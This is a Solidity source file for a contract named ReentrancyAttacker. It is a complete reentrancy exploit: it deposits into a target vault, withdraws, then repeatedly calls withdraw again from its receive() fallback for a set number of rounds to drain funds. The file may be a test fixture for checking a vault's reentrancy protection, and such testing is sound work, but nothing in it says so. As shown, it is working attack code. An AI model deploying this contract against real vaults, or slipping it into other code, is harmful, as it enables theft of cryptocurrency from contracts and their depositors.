// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IVault {
    function deposit() external payable;
    function withdraw(uint256 amount) external;
}

contract ReentrancyAttacker {
    IVault public vault;
    uint256 public reenterAmount;
    uint256 public maxRounds;
    uint256 public rounds;

    constructor(address vaultAddr) {
        vault = IVault(vaultAddr);
    }

    function attack(uint256 amount, uint256 _maxRounds) external payable {
        require(msg.value == amount, "fund mismatch");
        reenterAmount = amount;
        maxRounds = _maxRounds;
        rounds = 0;

        vault.deposit{value: amount}();
        vault.withdraw(amount);
    }

    receive() external payable {
        if (rounds < maxRounds) {
            rounds++;
            // Try to withdraw if possible
            try vault.withdraw(reenterAmount) {} catch {}
        }
    }
}
